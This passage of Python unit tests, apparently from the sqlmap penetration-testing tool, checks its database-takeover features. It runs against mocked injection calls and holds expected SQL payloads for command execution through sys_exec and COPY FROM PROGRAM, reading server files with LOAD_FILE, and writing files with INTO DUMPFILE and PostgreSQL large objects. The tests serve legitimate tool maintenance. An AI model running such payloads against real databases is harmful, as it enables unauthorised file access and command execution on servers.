        _os = kb.os
        try:
            kb.os = OS.LINUX
            t.udfSetRemotePath()
            self.assertEqual(t.udfRemoteFile, "/tmp/libsxyz.so")

            kb.os = OS.WINDOWS
            t.udfSharedLibExt = "dll"
            t.udfSetRemotePath()
            self.assertEqual(t.udfRemoteFile, "libsxyz.dll")
        finally:
            kb.os = _os

    def test_quotes_and_custom_arguments(self):
        set_dbms("MySQL")
        u = self._udf()
        captured = []
        self.patch(self.module.inject, "goStacked", lambda q, silent=False: captured.append(q))
        u.udfExecCmd("ls '/tmp'")
        self.assertEqual(captured.pop(), "SELECT sys_exec(0x%s)" % encodeHex("ls '/tmp'", binary=False))

        # arguments of a custom (user provided) UDF
        u.udfs = {"my_fn": {"input": ["string", "int"]}}
        u.udfExecCmd("'foo',1", udfName="my_fn")
        self.assertEqual(captured.pop(), "SELECT my_fn(0x666f6f,1)")


class TestSpecialFiles(_FsBase):
    import plugins.generic.filesystem as module

    def _path(self, name, content):
        path = os.path.join(tempfile.mkdtemp(), name)
        with open(path, "wb") as f:
            f.write(content)
        self.addCleanup(shutil.rmtree, os.path.dirname(path))
        return path

    def test_trailing_underscore_is_not_decloaked(self):
        set_dbms("MySQL")
        path = self._path("notes_", b"data")
        calls = []

        class FS(self.module.Filesystem):
            def checkDbmsOs(self):
                pass

            def cleanup(self, *a, **k):
                pass

            def stackedWriteFile(self, localFile, *a, **k):
                calls.append(localFile)

        conf.fileWrite = path
        FS().writeFile(path, "/tmp/notes")
        self.assertEqual(calls, [path])

    def test_empty_file(self):
        set_dbms("MySQL")
        path = self._path("empty", b"")
        fs = self.module.Filesystem()
        self.assertEqual(fs.fileEncode(path, "hex", True), ["''"])
        self.assertEqual(fs.fileEncode(path, "hex", False), ["''"])
        self.patch(self.module.inject, "getValue", lambda q, *a, **k: "0")
        self.assertIs(fs._checkFileLength(path, "/tmp/empty"), True)
        self.patch(self.module.inject, "getValue", lambda q, *a, **k: None)
        self.assertIs(fs._checkFileLength(path, "/tmp/empty"), False)

    def test_sqlite_textual_quotes(self):
        from plugins.dbms.sqlite import SQLiteMap
        import plugins.dbms.sqlite.filesystem as smod
        set_dbms("SQLite")
        path = self._path("quotes", b"it's 'quoted'")
        queries = []
        handler = SQLiteMap()
        handler._checkFunction = lambda name: name != "unhex"
        handler.askCheckWrittenFile = lambda *a, **k: True
        self.patch(smod.inject, "getValue", lambda q, *a, **k: queries.append(q))
        handler.nonStackedWriteFile(path, "/tmp/quotes", "text")
        self.assertEqual(queries, ["writefile('/tmp/quotes','it''s ''quoted''')"])


    def test_sqlite_attach(self):
        import sqlite3
        import plugins.dbms.sqlite.filesystem as smod
        set_dbms("SQLite")
        content = b"<?php /*" + b"\x00'x" * 2000 + b"*/ ?>"
        path = self._path("foo.php", content)
        remote = path + ".remote"
        handler = smod.Filesystem()
        handler._checkFunction = lambda name: False
        connection = sqlite3.connect(":memory:")
        self.patch(smod.inject, "goStacked", lambda q, *a, **k: connection.executescript(q))
        self.assertTrue(handler.stackedWriteFile(path, remote, "text"))
        connection.close()

        with open(remote, "rb") as f:
            self.assertIn(content, f.read())        # Note: in one piece

        with open(path, "wb") as f:
            f.write(b"x" * 65536)
        self.assertRaises(smod.SqlmapUnsupportedFeatureException, handler.stackedWriteFile, path, remote, "text")

    def test_postgresql_large_object(self):
        import base64
        import re
        import plugins.dbms.postgresql.filesystem as pmod
        set_dbms("PostgreSQL")
        content = b"\x00\xff'foo" * 100
        path = self._path("foo.bin", content)
        queries = []
        handler = pmod.Filesystem()
        handler.askCheckWrittenFile = lambda *a, **k: True
        self.patch(pmod.inject, "getValue", lambda q, *a, **k: queries.append(q))
        self.assertTrue(handler.nonStackedWriteFile(path, "/tmp/foo", "binary"))

        written = b""
        for offset, chunk in re.findall(r"LO_PUT\(\d+,(\d+),DECODE\('([^']+)'", " ".join(queries)):
            self.assertEqual(int(offset), len(written))
            written += base64.b64decode(chunk)

        self.assertEqual(written, content)
        self.assertIn("LO_EXPORT(", queries[-2])
        self.assertIn("LO_UNLINK(", queries[-1])


class TestMySQLLoadDataInfile(_FsBase):
    # name of the file has to be a string literal (i.e. 0x... is a syntax error)
    def test_file_name_not_escaped(self):
        from lib.core.unescaper import unescaper
        from plugins.dbms.mysql.syntax import Syntax

        set_dbms("MySQL")
        saved = dict(unescaper)
        unescaper["MySQL"] = Syntax.escape

        try:
            query = "LOAD DATA INFILE '/tmp/tmpfoobar' INTO TABLE sqlmapfile"
            self.assertEqual(unescaper.escape(query), query)
            self.assertEqual(unescaper.escape("SELECT 'a'"), "SELECT 0x61")
        finally:
            unescaper.clear()
            unescaper.update(saved)


class TestMySQLStackedReadMissing(_FsBase):
    def test_null_not_written_as_content(self):
        import plugins.dbms.mysql.filesystem as mod

        set_dbms("MySQL")
        stacked = []

        class FS(mod.Filesystem):
            def createSupportTbl(self, *a, **k):
                pass

            def getRemoteTempPath(self):
                conf.tmpPath = "/tmp"

        self.patch(mod.inject, "goStacked", lambda q, *a, **k: stacked.append(q))
        self.patch(mod.inject, "getValue", lambda q, *a, **k: None)
        self.assertIsNone(FS().stackedReadFile("/missing"))
        self.assertTrue(stacked[0].startswith("SELECT IFNULL(HEX(LOAD_FILE('/missing')),'') INTO DUMPFILE '/tmp/"))


class TestPostgreSQLStackedRead(_FsBase):
    def test_udf_used_only_as_a_fallback(self):
        import plugins.dbms.postgresql.filesystem as mod
        from lib.core.exception import SqlmapUnsupportedFeatureException

        def _unsupported():
            raise SqlmapUnsupportedFeatureException("unsupported feature on PostgreSQL 16 (64-bit)")

        fs = mod.Filesystem()
        fs.initEnv = _unsupported
        fs.udfEvalCmd = lambda cmd, udfName: "udf"

        self.patch(mod.inject, "getValue", lambda *args, **kwargs: "666f6f")
        self.assertEqual(fs.stackedReadFile("/etc/hostname"), "666f6f")

        self.patch(mod.inject, "getValue", lambda *args, **kwargs: None)
        self.assertEqual(fs.stackedReadFile("/etc/missing"), None)

        fs.initEnv = lambda: None
        self.assertEqual(fs.stackedReadFile("/etc/hostname"), "udf")


class TestMySQLUnionWriteFile(_FsBase):
    # Regression: the hex payload fed to 'INTO DUMPFILE' must be wrapped in
    # CAST(... AS BINARY). Without it MariaDB converts it to the (character)
    # type of the UNION column, corrupting binary bytes and truncating files
    # larger than ~64 KB.
    def test_dumpfile_payload_cast_as_binary(self):
        import plugins.dbms.mysql.filesystem as mod

        set_dbms("MySQL")
        _origInjection = kb.get("injection")
        self.addCleanup(lambda: kb.__setitem__("injection", _origInjection))
        kb.injection = type("I", (), {"place": "GET"})()

        fs = mod.Filesystem()
        self.patch(fs, "fileEncode", lambda localFile, enc, single: ["0x4142"])
        seen = {}
        self.patch(mod, "unionUse", lambda sql, **k: seen.setdefault("sql", sql))
        self.patch(fs, "askCheckWrittenFile", lambda l, r, forceCheck=False: True)

        fs.unionWriteFile("local", "/tmp/out.bin", "binary")

        self.assertIn("CAST(0x4142 AS BINARY) INTO DUMPFILE '/tmp/out.bin'", seen["sql"])

    # Regression (#6223): technique of the last query (e.g. boolean-based blind) was being used
    def test_union_technique_used(self):
        import plugins.dbms.mysql.filesystem as mod
        from lib.core.common import getTechnique, setTechnique
        from lib.core.enums import PAYLOAD

        set_dbms("MySQL")
        _origInjection = kb.get("injection")
        self.addCleanup(lambda: kb.__setitem__("injection", _origInjection))
        self.addCleanup(setTechnique, getTechnique())
        kb.injection = type("I", (), {"place": "GET"})()

        fs = mod.Filesystem()
        self.patch(fs, "fileEncode", lambda localFile, enc, single: ["0x4142"])
        seen = {}
        self.patch(mod, "unionUse", lambda sql, **k: seen.setdefault("technique", getTechnique()))
        self.patch(fs, "askCheckWrittenFile", lambda l, r, forceCheck=False: True)

        setTechnique(PAYLOAD.TECHNIQUE.BOOLEAN)
        fs.unionWriteFile("local", "/tmp/out.bin", "binary")

        self.assertEqual(seen["technique"], PAYLOAD.TECHNIQUE.UNION)


class TestMySQLStackedWrite(_FsBase):
    def test_packet_size_never_decreased(self):
        import plugins.dbms.mysql.filesystem as mod

        set_dbms("MySQL")
        handle, path = tempfile.mkstemp()
        os.write(handle, b"\0" * (2 * 1024 * 1024))
        os.close(handle)
        stacked = []

        class FS(mod.Filesystem):
            def createSupportTbl(self, *a, **k):
                pass

        self.patch(mod.inject, "goStacked", lambda q, *a, **k: stacked.append(q))
        try:
            fs = FS()
            fs.fileEncode = lambda *a, **k: ["0x00"]
            fs.askCheckWrittenFile = lambda *a, **k: True
            fs.stackedWriteFile(path, "/tmp/foo", "binary")
        finally:
            os.remove(path)

        self.assertIn("SET GLOBAL max_allowed_packet = CAST(GREATEST(@@global.max_allowed_packet,%d) AS UNSIGNED)" % (2 * 1024 * 1024 + 2048), stacked)


class TestPostgreSQLCopyExec(_FsBase):
    # Regression: COPY ... FROM PROGRAM output is read back with an aggregate so
    # it works through blind techniques too (a plain multi-row SELECT raised a
    # cardinality-violation subquery error and returned nothing).
    def test_output_read_with_string_agg(self):
        import plugins.dbms.postgresql.takeover as mod

        set_dbms("PostgreSQL")
        conf.direct = True
        tk = mod.Takeover()
        tk.cmdTblName = "sqlmapoutput"
        tk.tblField = "data"

        seen = {}
        self.patch(mod.inject, "goStacked", lambda q, *a, **k: None)

        def getValue(q, *a, **k):
            seen["q"] = q
            return "a\nb"
        self.patch(mod.inject, "getValue", getValue)
        out = tk.copyExecCmd("echo x")

        self.assertIn("STRING_AGG(data,CHR(10))", seen["q"])
        self.assertEqual(out, "a\nb")

        self.patch(mod.inject, "getValue", lambda q, *a, **k: " ")  # Note: command without an output
        self.assertIsNone(tk.copyExecCmd("true"))


if __name__ == "__main__":
    unittest.main()


def tearDownModule():
    reset_dbms()   # clear any DBMS forced via set_dbms() so it can't leak into later test modules
